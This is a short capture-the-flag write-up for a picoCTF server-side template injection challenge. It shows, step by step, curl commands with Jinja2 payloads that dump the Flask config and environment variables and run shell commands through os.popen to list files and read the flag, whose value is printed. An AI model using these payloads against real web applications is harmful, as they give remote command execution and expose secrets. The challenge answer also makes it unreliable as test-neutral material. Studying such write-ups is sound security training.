## Server Side Template Injection 
## Type : Web exploitation
## Difficulty : Easy

We are presented with a simple web application that allows user to announce
messages.

### 1. Testing for STTI vuln

```bash
curl -X POST http://rescued-float.picoctf.net:62613/ -d "content={{ config }}" -L
```

The app uses Jinja 2 template engine.
Flask app config is returned.The application is vulnerable to STTI and code
injection.

### 2. Exploring the Template Environment
Checking what is accessible
We can access classes and subclasses

```bash
#class aceess
curl -X POST http://rescued-float.picoctf.net:62613/ -d "content={{ ''.__class__ }}" -L

#subclasses aceess
curl -X POST http://rescued-float.picoctf.net:62613/ -d "content={{ ''.__class__.__mro__[1].__subclasses__()[258] }}" -L
```

### Finding the right attack vector
I found out that lipsum provides access to the os modules but showed  env variables and not the flag

```bash
# Check environment variables
curl -X POST http://rescued-float.picoctf.net:62613/ -d "content={{ lipsum.__globals__.os.environ }}" -L

```
### File System Exploration
Listing directory contents

```bash
curl -X POST http://rescued-float.picoctf.net:62613/ -d "content={{ lipsum.__globals__['os'].popen('ls -la').read() }}" -L

#-rw-r--r-- 1 root root   58 Aug 21 19:27 flag

```
A file named flag is in the directory listing.

### Retrieving the flag
Read the flag file
```bash
curl -X POST http://rescued-float.picoctf.net:62613/ -d "content={{ lipsum.__globals__['os'].popen('cat flag').read() }}" -L

#picoCTF{s4rv3r_s1d3_t3mp14t3_1nj3ct10n5_4r3_c001_4675f3fa}
```
